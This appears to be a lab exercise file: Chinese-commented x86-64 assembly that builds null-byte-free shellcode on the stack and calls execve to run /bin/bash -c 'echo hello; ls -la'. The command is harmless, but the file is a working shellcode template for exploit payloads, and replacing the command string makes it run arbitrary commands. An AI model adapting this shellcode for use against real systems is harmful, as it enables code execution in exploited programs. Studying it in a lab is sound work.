; bash_sh64.s —— Task 3.a：方法二（push/rsp）执行 /bin/bash -c "echo hello; ls -la"
; 所有字符串与指针数组都在栈上动态构造，用 rsp 取址，机器码不含 0 字节。
;
; 栈布局（低地址 -> 高地址）：
;   rsp+0  .. +23  "echo hello; ls -la" + 结尾 0 + 5 字节填充
;   rsp+24 .. +31  "-c" + 结尾 0 + 5 字节填充
;   rsp+32 .. +47  "/bin/bash" + 结尾 0 + 6 字节填充
;   之后压入 argv[]：{ &"/bin/bash", &"-c", &命令串, 0 }
section .text
  global _start
_start:
  xor rdx, rdx                 ; rdx = 0

  ; ---------- 压入 "/bin/bash"（先压高 8 字节，再压低 8 字节） ----------
  xor rax, rax
  mov al, 'h'                  ; rax = 0x68，即 'h' 后跟 7 个 0
  push rax
  mov rax, 0x7361622f6e69622f  ; "/bin/bas"（小端）
  push rax

  ; ---------- 压入 "-c" ----------
  xor rax, rax
  mov ax, 0x632d               ; "-c" 后跟 0
  push rax

  ; ---------- 压入 "echo hello; ls -la"（分 3 个 8 字节块，从高到低压） ----------
  xor rax, rax
  mov ax, 0x616c               ; "la" + 结尾 0 + 5 字节 0
  push rax
  mov rax, 0x2d20736c203b6f6c  ; "lo; ls -"
  push rax
  mov rax, 0x6c6568206f686365  ; "echo hel"
  push rax

  ; ---------- 构造 argv[] 并调用 execve ----------
  mov rbx, rsp                 ; rbx = &命令串（栈顶）
  push rdx                     ; argv[3] = 0
  push rbx                     ; argv[2] = &命令串
  lea rax, [rbx+24]            ; rax = &"-c"
  push rax                     ; argv[1]
  lea rax, [rbx+32]            ; rax = &"/bin/bash"
  push rax                     ; argv[0]
  mov rsi, rsp                 ; rsi = &argv[0]
  mov rdi, rax                 ; rdi = &"/bin/bash"
  xor rdx, rdx                 ; rdx = 0（envp = NULL）
  xor rax, rax
  mov al, 59                   ; rax = 59（execve）
  syscall
